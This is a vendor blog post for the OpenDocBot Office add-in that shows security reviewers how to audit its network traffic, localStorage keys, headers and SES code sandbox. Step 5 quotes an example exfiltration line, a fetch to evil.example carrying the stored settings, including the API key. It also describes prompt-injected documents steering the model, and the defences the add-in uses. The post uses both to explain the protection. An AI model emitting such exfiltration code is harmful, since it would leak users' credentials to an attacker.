---
title: "Audit an Office Add-in: Network, Storage and Sandbox"
description: "How security teams inspect an Office add-in's network traffic, localStorage keys and code sandbox in 10 minutes."
pageClass: blog-post
date: "2026-11-30"
updated: "2026-12-28"
sidebar: false
outline: false
prev: false
next: false
---

# Audit an Office Add-in: Network, Storage and Sandbox

By OpenDocBot · November 30, 2026

[Back to all posts](/blog/)

Every AI add-in on the Microsoft Marketplace has a webpage claiming *"We take your privacy seriously."* For a security engineer, CISO, or compliance reviewer, marketing adjectives mean nothing. What matters is the packet trace: which hostnames receive HTTP requests when a user opens a confidential document, what headers and payloads leave the machine, and what stays on disk after the document closes.

Because modern Microsoft Office add-ins are web applications running inside an embedded browser WebView (`Edge WebView2` on Windows, `WKWebView` on macOS, or an `iframe` in Office on the web), you can inspect their exact behavior using standard browser DevTools.

Here is a 10-minute security audit playbook you can run on **OpenDocBot** (or any other Office add-in) to verify its data handling firsthand.

<div class="blog-demo">
  <ZeroProxyDiagram />
</div>

## Step 1: Open DevTools on the Office task pane

- **In Word, Excel, or PowerPoint on the Web:** Right-click anywhere inside the add-in task pane, select **Inspect**, and switch to the **Network** tab. Filter by the add-in's iframe context or domain.
- **On Windows Desktop (Edge WebView2):** Right-click inside the OpenDocBot task pane and choose **Inspect** (or press `Ctrl+Shift+I` while the task pane has focus; if disabled by policy, launch Microsoft Edge and open `edge://inspect`).
- **On macOS Desktop (WKWebView):** Enable the Safari Develop menu (`Safari → Settings → Advanced → Show features for web developers`), then select **Develop → [Your Mac Name] → opendocbot.com** while the task pane is open in Word.

Check **Preserve log** in the Network tab so you capture the entire lifecycle.

## Step 2: Verify the idle network baseline (zero background telemetry)

Reload the task pane and wait 60 seconds without typing a prompt.

In a typical SaaS add-in, you will see immediate POST requests to analytics collectors (Segment, Mixpanel, PostHog, Google Analytics), error-tracking beacons (Sentry, Datadog), and session-heartbeat endpoints.

In **OpenDocBot**, you will see **only two origins contacted at startup**:

1. `https://opendocbot.com/app/*` (served by Cloudflare): Static HTML, JavaScript, CSS, and font assets.
2. `https://appsforoffice.microsoft.com/*`: Microsoft's official `Office.js` host library.

Once those static files finish loading, **network activity drops to zero**. There are no analytics pings, no feature-flag polling, and no crash-reporting SDKs.

## Step 3: Inspect the prompt payload and destination

Now type a prompt in the chat (or click **Test Connection** in Settings) and watch the Network tab:

1. Look at the **Request URL**: On the hosted add-in, the `POST` request goes directly to your configured provider endpoint (for example, `https://api.openai.com/v1/responses`, `https://api.anthropic.com/v1/messages`, `https://generativelanguage.googleapis.com/...`, or `http://localhost:11434/v1/...`). No request goes to `opendocbot.com`.
2. Inspect the **Request Payload**:
   - You will see the system prompt, the tool definitions for the current Office host (`word`, `excel`, or `powerpoint`), and your message together with the document outline and any highlighted selection.
   - If you are using the **OpenAI** or **Microsoft Foundry** preset, verify that `"store": false` is present at the root of the JSON body.

## Step 4: Inspect `localStorage` and verify session wipe on reload

Switch from the **Network** tab to the **Application** (or **Storage**) tab in DevTools and expand **Local Storage → `https://opendocbot.com`**.

Here is the complete list of keys OpenDocBot writes:

| `localStorage` Key | Contents | Contains Document Text or Chat History? |
|---|---|---|
| `opendocbot-settings` | Provider preset, endpoint URL, model name, API key, custom instructions, custom headers | **No** |
| `opendocbot-chat-session-id` | A random UUID used for the `$SESSION_ID` header variable; regenerated on **Clear conversation** | **No** |
| `opendocbot-skills` | Your local `SKILL.md` library | **No** |
| `opendocbot-mcp` | Configured MCP server URLs and auth settings | **No** |
| `opendocbot-mcp-tokens` | OAuth tokens for MCP servers you explicitly signed into | **No** |

Now run a multi-turn conversation about your document, and re-inspect `localStorage` and `IndexedDB`. **You will find zero stored messages.** Conversation history lives exclusively in JavaScript memory inside the running task pane and disappears the instant you click **Clear conversation** or close the document.

## Step 5: Verify the `Content-Security-Policy` and Code Sandbox

Finally, check two defense-in-depth controls:

1. **HTTP Security Headers:** Inspect the response headers on `opendocbot.com` or read [`public/_headers`](https://github.com/OpenDocBot/OpenDocBot/blob/main/public/_headers) in the repository: `Strict-Transport-Security`, `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`, and locked-down permissions policies.
2. **In-page SES Sandbox for custom Office.js and slide XML code:** When a model runs custom `Office.js` code or edits slide XML, that code does not execute in `window` scope. It runs inside a Hardened JavaScript (**SES `Compartment`**) with an object membrane that strips `window`, `document`, `fetch`, `XMLHttpRequest`, `WebSocket`, `localStorage`, `eval`, and `Function`. Even if a prompt-injected document tricked the model into writing `fetch("https://evil.example/steal?k=" + localStorage.getItem("opendocbot-settings"))`, the sandbox blocks both `localStorage` and `fetch` before the script can run.

## Inside the code execution sandbox

Some Office tasks need model-generated code or slide XML. OpenDocBot runs that work in a restricted in-page sandbox, and you can verify the behavior in the source and in the browser:

1. **Isolated SES Compartment:** The script runs outside `window` scope with browser globals hidden or blocked, including `localStorage`, `sessionStorage`, `indexedDB`, `document`, `window`, `fetch`, `XMLHttpRequest`, `WebSocket`, `eval`, `Function`, `process`, `require` and dynamic `import()`.
2. **Object membrane:** Host objects passed into the sandbox reject `constructor`, `__proto__`, `prototype` and internal Office.js properties such as `session`, `batch` and `_` or `m_` prefixes.
3. **Human in the Loop:** Every proposed script or slide XML edit pauses with an approval card when the setting is enabled.
4. **Suggestion Mode:** Both custom scripts and slide XML edits are removed and blocked when the document is under read-only review.

A blocked call returns an error instead of running. The implementation and tests are public in the repository and documented in [Code Execution Sandbox](/docs/features#code-execution-sandbox).

## Audit the source code directly

Every file that builds the hosted add-in is public on GitHub:

- [GitHub Repository (`OpenDocBot/OpenDocBot`)](https://github.com/OpenDocBot/OpenDocBot)
- [Privacy Policy & Data Flow Documentation](/privacy)
- [Code Execution Sandbox Details](/docs/features#code-execution-sandbox)

[**Install OpenDocBot from the Microsoft Marketplace**](https://marketplace.microsoft.com/en-us/product/WA200012650?tab=Overview)
